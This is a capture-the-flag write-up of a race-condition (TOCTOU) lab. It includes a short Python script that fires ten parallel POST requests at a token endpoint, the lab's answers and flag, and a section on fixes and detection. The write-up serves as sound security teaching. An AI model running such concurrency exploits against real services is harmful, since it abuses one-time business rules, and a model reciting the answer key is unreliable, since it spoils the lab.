<div align="center">

# 🍪 ONE TOKEN TOO MANY: A RACE CONDITION IN A TOKEN API

### Ten parallel POST requests get ten valid tokens for a report that may only ever have one

![type](https://img.shields.io/badge/type-web%20post--mortem-f43f5e?style=flat-square&labelColor=1b1b1b)
![vuln](https://img.shields.io/badge/vulnerability-race%20condition%20(TOCTOU)-f43f5e?style=flat-square&labelColor=1b1b1b)
![method](https://img.shields.io/badge/endpoint-POST%20%2Fapi%2Freports%2F12%2Fissue--token-f43f5e?style=flat-square&labelColor=1b1b1b)
![answers](https://img.shields.io/badge/answers-6%2F6-f43f5e?style=flat-square&labelColor=1b1b1b)

</div>

---

> Nothing is hidden in this write-up. The flag, every token and the complete exploit script are shown, and every step has the exact command that produces it.

## 1. Incident summary

| | |
|---|---|
| **What** | An incident review portal issues a temporary investigation token for a suspicious report. The rule is simple: **one report can have only one valid token.** |
| **What went wrong** | The backend checks the rule and records the result in **separate steps**. Ten requests sent at the same moment all pass the check before the report is marked as processed. |
| **Impact** | Ten valid tokens for the same report (`INV-12-...`), which breaks the one-token rule. |
| **Root cause** | A **race condition** (time-of-check to time-of-use): the check and the update are not one atomic step. |
| **Not the cause** | The AI classifier. It is marked `assist-only` and only gives a risk recommendation. The backend must enforce the rule. |
| **Flag** | `THM{one_token_too_many}` |

```mermaid
sequenceDiagram
    autonumber
    participant A as Attacker (10 threads)
    participant B as Backend
    participant D as Report 12 state
    par request 1..10 at the same moment
        A->>B: POST /api/reports/12/issue-token
        B->>D: step 1: has a token? (no, for all ten)
        B->>B: step 2: generate token
        B->>D: step 3: mark processed
        B-->>A: success + a different token each
    end
    Note over D: Report 12 now holds 10 tokens
```

## 2. Answers

| # | Question | Answer |
|---|----------|--------|
| 1 | Vulnerability when multiple requests interact with the same resource at nearly the same time | `race condition` |
| 2 | What makes a race condition possible when several requests reach the same resource before the backend updates its state | `timing` |
| 3 | How many investigation tokens should one report generate | `one` |
| 4 | HTTP method used to issue the token | `POST` |
| 5 | Is the AI classifier the root cause of this vulnerability (yea/nay) | `nay` |
| 6 | Flag revealed after generating multiple investigation tokens for the same report | `THM{one_token_too_many}` |

## 3. Contents

1. [How the backend works](#4-how-the-backend-works)
2. [Exploring the portal](#5-exploring-the-portal)
3. [The sensitive request](#6-the-sensitive-request)
4. [Sending concurrent requests](#7-sending-concurrent-requests)
5. [The flag](#8-the-flag)
6. [Reproducing the race locally](#9-reproducing-the-race-locally)
7. [How to fix it](#10-how-to-fix-it)
8. [Detection and MITRE mapping](#11-detection-and-mitre-mapping)
9. [Lessons learned](#12-lessons-learned)

---

## 4. How the backend works

When the button **Issue Investigation Token** is pressed, the backend does three steps:

1. **Check** whether the report already has an investigation token.
2. **Generate** the investigation token.
3. **Mark** the report as processed.

Used one request at a time, this is safe. The problem appears when several requests arrive together: they can all pass step 1 before any of them reaches step 3, because the state has not been updated yet. That gap in time is what makes a race condition possible. This is the answer *timing*.

## 5. Exploring the portal

The portal shows the suspicious report and the **AI Incident Reviewer**:

| Field | Value |
|-------|-------|
| Report | `#12`, suspicious login activity detected |
| Failed logins | 12 |
| Unknown IP | Yes |
| Sensitive endpoint | `/admin/reports` |
| Time | 03:14 AM |

The AI Incident Reviewer is marked `assist-only`. The page itself says it only classifies risk and that the backend must enforce the one-token rule.

![Incident Review Portal](images/01_portal_report_12.png)

Used normally, the portal behaves correctly: the first click on **Issue Investigation Token** creates a token (`Token issued` changes from `No` to `Yes`) and a second click is rejected. **Reset Lab** puts the report back to its initial state before the concurrent test.

## 6. The sensitive request

The button sends this request to the backend:

```http
POST /api/reports/12/issue-token
```

| Part | Meaning |
|------|---------|
| `POST` | tells the server to perform an action that changes data (the answer for the HTTP method) |
| `/api/reports/12/issue-token` | the token-generation API path |
| `12` | the ID of the report |

Before the request the report has no token. After it, the report must have exactly one token.

## 7. Sending concurrent requests

Clicking quickly is not reliable, so a short Python script ([`scripts/race.py`](scripts/race.py)) was written on the attack machine. It sends **ten POST requests at the same time** with a thread pool (`max_workers=10`) and prints every response. The target IP is given as an argument:

```python
import concurrent.futures
import requests
import sys

URL = "http://%s/api/reports/12/issue-token" % sys.argv[1]

def issue_token():
    response = requests.post(URL)
    return response.json()

with concurrent.futures.ThreadPoolExecutor(max_workers=10) as executor:
    results = list(executor.map(lambda _: issue_token(), range(10)))

for result in results:
    print(result)
```

How it works, line by line:

| Code | Meaning |
|------|---------|
| `URL = "http://%s/api/reports/12/issue-token" % sys.argv[1]` | builds the target URL from the IP given on the command line |
| `requests.post(URL)` | one token request; `.json()` turns the answer into a dictionary |
| `ThreadPoolExecutor(max_workers=10)` | ten threads, so ten requests can be in flight together |
| `executor.map(lambda _: issue_token(), range(10))` | runs `issue_token()` ten times across the threads |
| `for result in results: print(result)` | prints every response |

The script was created with a here-document, so the file content is exactly the script above:

![Creating race.py](images/02_race_script_created.png)

Running it against the lab machine:

```bash
python3 race.py 10.128.153.86
```

![Race condition output](images/03_race_script_output.png)

All ten requests succeeded (`'status': 'success'`, `'message': 'Investigation token issued.'`, `'ai_risk': 'High'`) and each returned a different token for the same report:

| # | Token |
|---|-------|
| 1 | `INV-12-031FLZ` |
| 2 | `INV-12-R1GT73` |
| 3 | `INV-12-UQ6K2I` |
| 4 | `INV-12-CV6R12` |
| 5 | `INV-12-X1NN5L` |
| 6 | `INV-12-IX2ELZ` |
| 7 | `INV-12-A9QL64` |
| 8 | `INV-12-D3WWSU` |
| 9 | `INV-12-OCENG1` |
| 10 | `INV-12-QC607O` |

A correct backend would have returned **one token and nine rejections**. The race condition is confirmed.

## 8. The flag

After refreshing the portal, the page shows `Race condition detected: this report generated multiple tokens.` and the **Investigation Complete** box with the flag. The **Token History** table lists all 10 tokens for report 12 and the label `Duplicate tokens detected`. Two of the rows, `INV-12-031FLZ` and `INV-12-UQ6K2I`, were issued at the same second (`16:53:13`), which is the race in the data itself.

![Flag and Token History](images/04_flag_and_token_history.png)

**Flag: `THM{one_token_too_many}`**

The portal also states the root cause: the AI classifier behaved correctly, but the backend failed to enforce the one-token rule under concurrent requests. This is why the answer to the AI question is `nay`.

## 9. Reproducing the race locally

The live lab is not needed to understand the bug. [`scripts/race_demo.py`](scripts/race_demo.py) is a small model of the same rule, in plain Python with no network. It has the three steps (check, generate, mark) with a short delay between the check and the update, which is the race window:

```bash
python3 scripts/race_demo.py
```

```text
vulnerable, one at a time          requests=10  success=1  rejected=9  tokens stored=1  ok
vulnerable, 10 at the same time    requests=10  success=10 rejected=0  tokens stored=10  RACE CONDITION
fixed (lock), 10 at the same time  requests=10  success=1  rejected=9  tokens stored=1  ok
```

| Run | Meaning |
|-----|---------|
| vulnerable, one at a time | the rule holds: 1 success, 9 rejections |
| vulnerable, 10 at the same time | all ten pass the check before the state changes: 10 tokens, the lab result |
| fixed (lock) | the same ten parallel requests, but check and update run inside one lock: 1 token again |

## 10. How to fix it

The backend has to enforce the rule safely even when many requests arrive at once:

| Defence | What it does |
|---------|--------------|
| **Atomic operations** | check and update the state as one indivisible step, so no request can slip in between (the `fixed` run above uses a lock for this) |
| **Database locking** | only one request at a time may process a given report |
| **Transactions and uniqueness constraints** | a database constraint such as one token per report ID makes duplicates impossible even if the code has a bug |
| **Idempotency controls** | repeated requests for the same logical operation must not create extra tokens |

The strongest of these is the **uniqueness constraint**, because it still protects the data when the application code is wrong.

## 11. Detection and MITRE mapping

| Signal | Where to look |
|--------|---------------|
| Many identical requests to a state-changing endpoint within milliseconds from one source | web server and API gateway logs |
| More than one token (or coupon, claim, transfer) for the same object ID | application database, scheduled consistency check |
| Several `success` responses for an operation that should succeed once | application logs |

| Framework | Item | Relevance |
|-----------|------|-----------|
| CWE | CWE-362 Race Condition, CWE-367 TOCTOU | the weakness |
| OWASP | Business logic flaw (API6, Unrestricted Access to Sensitive Business Flows) | one-time rule broken |
| MITRE ATT&CK | T1190 Exploit Public-Facing Application | concurrent requests to the API |

## 12. Lessons learned

- **A check that works for sequential requests can still fail under concurrency.** Test sensitive actions (tokens, coupons, money transfers, gift claims) with parallel requests.
- **The sensitive request here was a state-changing `POST`.** Any operation that should happen only once is a candidate for a race condition.
- **AI recommendations are advisory.** Security rules must always be enforced by the backend, not by the classifier.
- **Make the check and the update one step.** Locks, transactions and uniqueness constraints turn a timing problem into a non-problem.

## Tools

A Linux attack machine, Python 3 with `requests` and `concurrent.futures`, a web browser.

## Repository layout

```text
images/    4 screenshots used in this write-up
scripts/   race.py (the exploit, as run), race_demo.py (local model, vulnerable and fixed)
```

---

<div align="center">

**exploitcartel ⚡ two requests at once is one request too many**

</div>
